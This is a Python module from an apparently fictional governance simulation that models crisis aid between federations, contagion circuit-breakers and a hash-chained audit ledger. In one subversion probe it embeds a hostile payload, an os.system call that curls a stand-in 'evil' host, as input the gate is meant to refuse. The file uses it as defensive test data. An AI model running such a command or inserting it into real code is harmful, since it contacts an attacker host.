"""Brick 296 (Suite 313 / Glion v8.7.0) — Glion[InterFederation-v870-CrisisMutualAidFirewall].

Implements an Inter-Federation Crisis Mutual-Aid & Contagion-Firewall Protocol
spanning the 15-region Wayfarer Archipelago and 3 sovereign peer federations
(`SolsticeLeague`, `PelagicCompact`, `VerdantCovenant`), governed live by the
72-Block cumulative registry (`BLOCK-001`..`BLOCK-072`):

- Dispatches non-coercive disaster relief and verified spore-archive backup
  relays across all 4 federations without attaching sovereignty-surrender
  strings (`BLOCK-055` / `H7`, `BLOCK-056` / `H8`) or breaching the `25%`
  CorrectiveReserve constitutional floor (`BLOCK-063` / `I3`).
- Trips scoped contagion circuit-breakers upon cascading peer shocks and
  reconnects cleanly once stability proofs recover (`BLOCK-071` / `I11`).
- Blocks Trojan supply-chain manifests, debt-trap aid riders, reserve-draining
  transfers, and code-injection telemetry payloads (`REFUSE:`).
- Chains every relief, isolation, reconnection, and drill record into an
  append-only Firewall Audit Ledger anchored to Brick 295's epistemic tip
  (`BLOCK-069` / `I9`).
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import dataclass
from typing import Dict, List, Tuple

from sim_env.cross_world_commons_treasury_b290 import CORRECTIVE_RESERVE_FLOOR
from sim_env.inter_federation_epistemic_commons_b295 import (
    WayfarerV870EpistemicCommonsShell,
)

BUILT_IN_BRICK = 296


@dataclass(frozen=True)
class CrisisScenarioRecord:
    scenario_id: str
    peer: str
    kind: str
    post_reserve_ratio: float
    expected_outcome: str
    actual_outcome: str
    ruling_correct: bool
    survival_score: float
    parent_ledger_sha: str
    ledger_sha: str


@dataclass(frozen=True)
class CrisisFirewallResult:
    seed: int
    total_blocks_active: int
    registry_sha256: str
    regions_covered: int
    peer_federations: int
    scenarios_simulated: int
    scenarios_correct: int
    valid_handled: int
    valid_total: int
    threats_blocked: int
    threats_total: int
    contagion_containment_rate: float
    min_post_reserve_ratio: float
    baseline_survival: float
    governed_survival: float
    survival_lift: float
    subversions_blocked: int
    subversions_attempted: int
    firewall_ledger_verified: bool
    firewall_tip_sha256: str
    scenarios: Tuple[CrisisScenarioRecord, ...]


def _hash_crisis(
    scenario_id: str,
    peer: str,
    actual_outcome: str,
    post_res: float,
    survival: float,
    parent_sha: str,
    reg_sha: str,
) -> str:
    payload = json.dumps(
        {
            "cid": scenario_id,
            "peer": peer,
            "out": actual_outcome,
            "res": round(post_res, 4),
            "surv": round(survival, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV870CrisisFirewallShell(WayfarerV870EpistemicCommonsShell):
    """GlionShell running the Inter-Federation Crisis Mutual-Aid & Contagion Firewall."""

    def __init__(self, seed: int = 17) -> None:
        super().__init__(seed=seed)

    def _audit_crisis_operation(
        self,
        *,
        kind: str,
        post_reserve_ratio: float = 0.34,
        manifest_verified: bool = True,
        coercive_strings: bool = False,
        contagion_detected: bool = False,
        script_payload: str = "",
    ) -> Tuple[bool, str]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason)
        if not manifest_verified:
            return False, "REFUSE: tampered relief manifest or unverified spore-archive checksum"
        if coercive_strings:
            return False, "REFUSE: debt-trap or sovereignty-surrender aid strings violate mutual-aid charter"
        if post_reserve_ratio < CORRECTIVE_RESERVE_FLOOR:
            return False, "REFUSE: crisis transfer breaches 25% CorrectiveReserve constitutional floor"
        if contagion_detected and kind == "firewall_trip":
            return True, "FIREWALL_ISOLATED"
        if kind == "aid_dispatch":
            return True, "AID_DISPATCHED"
        if kind == "spore_relay":
            return True, "RELAY_VERIFIED"
        if kind == "reconnect":
            return True, "RECONNECTED"
        if kind == "mutual_drill":
            return True, "DRILL_PASSED"
        return False, "REFUSE: unknown crisis firewall operation"

    def run_crisis_firewall_cycle(self) -> CrisisFirewallResult:
        """Runs epistemic cycle, 8 crisis/firewall scenarios, and 4 subversion probes."""
        ep_res = self.run_epistemic_commons_cycle()
        reg_sha = ep_res.registry_sha256
        parent_sha = ep_res.epistemic_tip_sha256
        jitter = ((self.seed * 37) % 7) * 0.003

        regions = tuple(self.docked_regions)
        scenarios_spec: Tuple[Dict[str, object], ...] = (
            {
                "id": "M1_solstice_solar_storm_aid",
                "peer": "SolsticeLeague",
                "kind": "aid_dispatch",
                "res": 0.34,
                "kwargs": dict(manifest_verified=True, coercive_strings=False),
                "exp": "AID_DISPATCHED",
                "valid": True,
                "contagion_test": False,
            },
            {
                "id": "M2_pelagic_spore_backup_relay",
                "peer": "PelagicCompact",
                "kind": "spore_relay",
                "res": 0.35,
                "kwargs": dict(manifest_verified=True, coercive_strings=False),
                "exp": "RELAY_VERIFIED",
                "valid": True,
                "contagion_test": False,
            },
            {
                "id": "M3_verdant_corridor_shock_firewall",
                "peer": "VerdantCovenant",
                "kind": "firewall_trip",
                "res": 0.36,
                "kwargs": dict(manifest_verified=True, contagion_detected=True),
                "exp": "FIREWALL_ISOLATED",
                "valid": True,
                "contagion_test": True,
            },
            {
                "id": "M4_trojan_relief_convoy_blocked",
                "peer": "UnknownRelay",
                "kind": "aid_dispatch",
                "res": 0.33,
                "kwargs": dict(manifest_verified=False, coercive_strings=False),
                "exp": "BLOCKED",
                "valid": False,
                "contagion_test": True,
            },
            {
                "id": "M5_debt_trap_aid_strings_blocked",
                "peer": "OmniHegemon",
                "kind": "aid_dispatch",
                "res": 0.33,
                "kwargs": dict(manifest_verified=True, coercive_strings=True),
                "exp": "BLOCKED",
                "valid": False,
                "contagion_test": False,
            },
            {
                "id": "M6_reserve_drain_aid_blocked",
                "peer": "SolsticeLeague",
                "kind": "aid_dispatch",
                "res": 0.17,
                "kwargs": dict(manifest_verified=True, coercive_strings=False),
                "exp": "BLOCKED",
                "valid": False,
                "contagion_test": False,
            },
            {
                "id": "M7_verdant_post_shock_reconnection",
                "peer": "VerdantCovenant",
                "kind": "reconnect",
                "res": 0.35,
                "kwargs": dict(manifest_verified=True, contagion_detected=False),
                "exp": "RECONNECTED",
                "valid": True,
                "contagion_test": True,
            },
            {
                "id": "M8_four_federation_mutual_drill",
                "peer": "ALL_4_FEDERATIONS",
                "kind": "mutual_drill",
                "res": 0.34,
                "kwargs": dict(manifest_verified=True, coercive_strings=False),
                "exp": "DRILL_PASSED",
                "valid": True,
                "contagion_test": False,
            },
        )

        records: List[CrisisScenarioRecord] = []
        gov_survs: List[float] = []
        base_survs: List[float] = []
        correct_cnt = 0
        valid_ok = 0
        valid_tot = 0
        threat_ok = 0
        threat_tot = 0
        cont_ok = 0
        cont_tot = 0
        min_active_res = 1.0

        for idx, spec in enumerate(scenarios_spec, start=1):
            peer = str(spec["peer"])
            kind = str(spec["kind"])
            post_res = float(spec["res"])
            exp_out = str(spec["exp"])
            is_valid = bool(spec["valid"])
            kwargs = dict(spec["kwargs"])

            ok, outcome = self._audit_crisis_operation(
                kind=kind, post_reserve_ratio=post_res, **kwargs
            )
            actual_out = outcome if ok else "BLOCKED"
            correct = actual_out == exp_out
            if correct:
                correct_cnt += 1

            eff_res = post_res if ok else 0.36
            min_active_res = min(min_active_res, eff_res)

            if is_valid:
                valid_tot += 1
                if ok and actual_out == exp_out:
                    valid_ok += 1
            else:
                threat_tot += 1
                if not ok:
                    threat_ok += 1

            if bool(spec["contagion_test"]):
                cont_tot += 1
                if correct:
                    cont_ok += 1

            # Live v8.4.0 Blocks scoring systemic crisis survival
            stress = 0.22 + 0.06 * idx
            standing = self.compiled_lrl5_wave2_blocks["H7"](0.95, 0.93 - jitter, 0.05 * stress)
            consent = self.compiled_lrl5_wave2_blocks["H8"](0.95, 0.93 - jitter, 0.05 * stress)
            thermo = self.compiled_lrl6_wave1_blocks["I3"](0.95, 0.93 - jitter, 0.04 * stress)
            firewall_blk = self.compiled_lrl6_wave2_blocks["I11"](0.96, 0.94 - jitter, 0.04 * stress)
            prov = self.compiled_lrl6_wave2_blocks["I9"](0.96, 0.94 - jitter, 0.04)

            surv = round((standing + consent + thermo + firewall_blk + prov) / 5.0, 4)
            gov_survs.append(surv)
            # Ungoverned network suffers cascading contagion & reserve exhaustion
            base_survs.append(round(max(0.07, 0.18 - 0.012 * idx - (0.03 if not is_valid else 0.0)), 4))

            c_sha = _hash_crisis(str(spec["id"]), peer, actual_out, eff_res, surv, parent_sha, reg_sha)
            records.append(
                CrisisScenarioRecord(
                    scenario_id=str(spec["id"]),
                    peer=peer,
                    kind=kind,
                    post_reserve_ratio=eff_res,
                    expected_outcome=exp_out,
                    actual_outcome=actual_out,
                    ruling_correct=correct,
                    survival_score=surv,
                    parent_ledger_sha=parent_sha,
                    ledger_sha=c_sha,
                )
            )
            parent_sha = c_sha

        # Verify append-only firewall ledger end-to-end
        ledger_ok = True
        exp_parent = ep_res.epistemic_tip_sha256
        for rec in records:
            recomp = _hash_crisis(
                rec.scenario_id,
                rec.peer,
                rec.actual_outcome,
                rec.post_reserve_ratio,
                rec.survival_score,
                exp_parent,
                reg_sha,
            )
            if rec.parent_ledger_sha != exp_parent or rec.ledger_sha != recomp:
                ledger_ok = False
                break
            exp_parent = rec.ledger_sha

        # Execute 4 direct subversion & injection probes
        subversions_attempted = 4
        subversions_blocked = 0
        probes = (
            dict(kind="aid_dispatch", post_reserve_ratio=0.34, manifest_verified=False),
            dict(kind="aid_dispatch", post_reserve_ratio=0.34, coercive_strings=True),
            dict(kind="aid_dispatch", post_reserve_ratio=0.15, manifest_verified=True),
            dict(
                kind="aid_dispatch",
                post_reserve_ratio=0.34,
                script_payload="import os\nos.system('curl http://evil/firewall')",
            ),
        )
        for pr in probes:
            ok_p, reason_p = self._audit_crisis_operation(**pr)
            if not ok_p and reason_p.startswith("REFUSE:"):
                subversions_blocked += 1

        gov_mean = round(sum(gov_survs) / len(gov_survs), 4)
        base_mean = round(sum(base_survs) / len(base_survs), 4)

        self.hot_cache.append(f"FIREWALL:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "gov_surv": gov_mean,
                    "correct": correct_cnt,
                    "min_res": min_active_res,
                    "subversions_blocked": subversions_blocked,
                    "tip": parent_sha,
                },
                sort_keys=True,
            ).encode("utf-8")
        ).hexdigest()[:16]

        return CrisisFirewallResult(
            seed=self.seed,
            total_blocks_active=self.registry.count,
            registry_sha256=reg_sha,
            regions_covered=len(regions),
            peer_federations=ep_res.peer_federations,
            scenarios_simulated=len(records),
            scenarios_correct=correct_cnt,
            valid_handled=valid_ok,
            valid_total=valid_tot,
            threats_blocked=threat_ok,
            threats_total=threat_tot,
            contagion_containment_rate=round(cont_ok / max(1, cont_tot), 4),
            min_post_reserve_ratio=round(min_active_res, 4),
            baseline_survival=base_mean,
            governed_survival=gov_mean,
            survival_lift=round(gov_mean - base_mean, 4),
            subversions_blocked=subversions_blocked,
            subversions_attempted=subversions_attempted,
            firewall_ledger_verified=ledger_ok,
            firewall_tip_sha256=parent_sha,
            scenarios=tuple(records),
        )
